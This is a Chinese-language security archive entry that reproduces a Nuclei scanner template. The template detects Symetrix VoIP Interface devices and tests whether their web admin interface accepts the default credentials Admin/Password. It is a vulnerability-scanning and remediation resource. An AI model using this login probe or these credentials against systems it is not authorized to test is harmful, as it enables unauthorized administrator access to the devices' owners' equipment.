---
title: 'symetrix-default-login: Symetrix VoIP Interface - Default Login'
cve: ''
severity: 高危
type: ''
vendor: symetrix
product: voip_interface
published: '2026-11-29'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/symetrix/symetrix-default-login.yaml
biupoc_url: https://poc.biu.life/ti/ymqjlLp_OlfCYEOadbhE-wIDxA5HjNMhvXXsePDBNXvCe8Drb7am-QPOYTYuMvyxNFwMDf3Hkr5LH4jSAP4dB2PuSYvd3-4InGxTng
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/symetrix/symetrix-default-login.yaml
---

# symetrix-default-login: Symetrix VoIP Interface - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ymqjlLp_OlfCYEOadbhE-wIDxA5HjNMhvXXsePDBNXvCe8Drb7am-QPOYTYuMvyxNFwMDf3Hkr5LH4jSAP4dB2PuSYvd3-4InGxTng) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：voip_interface
- **收录日期**：2026-11-29
- **PoC 状态**：Public

## 描述

Symetrix VoIP Interface devices may retain default credentials for their web administration interface.This template checks access using the Admin account and the default password Password.

## PoC

```yaml
id: symetrix-default-login

info:
  name: Symetrix VoIP Interface - Default Login
  author: mr-pmillz
  severity: high
  description: |
    Symetrix VoIP Interface devices may retain default credentials for their web administration interface.
    This template checks access using the Admin account and the default password Password.
  impact: |
    An attacker can access VoIP interface status and configuration with administrator privileges.
  remediation: |
    Change the default administrator password and restrict access to the VoIP management interface to trusted hosts.
  reference:
    - https://aveosystems.com/wp-content/uploads/product_pdfs/Symetrix_Radius_Mira_Connect.pdf
  classification:
    cwe-id: CWE-1392
  metadata:
    vendor: symetrix
    product: voip_interface
  tags: default-login,symetrix,voip

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: word
        part: body
        words:
          - "Symetrix"
          - "VoIP Interface"
        condition: and
        case-insensitive: true
        internal: true

  - raw:
      - |
        GET /quickstatus.html HTTP/1.1
        Host: {{Hostname}}
        User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:102.0) Gecko/20100101 Firefox/102.0
        Authorization: Basic {{base64(username + ':' + password)}}

    payloads:
      username:
        - Admin
      password:
        - Password
    attack: pitchfork
    matchers-condition: or
    matchers:
      - type: status
        status:
          - 200
# digest: 4a0a004730450220793ba7e0e4ae2164fc57119a1f848885bcb235252e4edb6a0dbbbbeddc4785ab022100802f74f22b834afddad13606643ccc8d4fd91dfae81554172e9ae259a2856393:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_symetrix-default-login-symetrix-voip-interface-default-login.yaml`](../../pocs/2026/2026_symetrix-default-login-symetrix-voip-interface-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/symetrix/symetrix-default-login.yaml
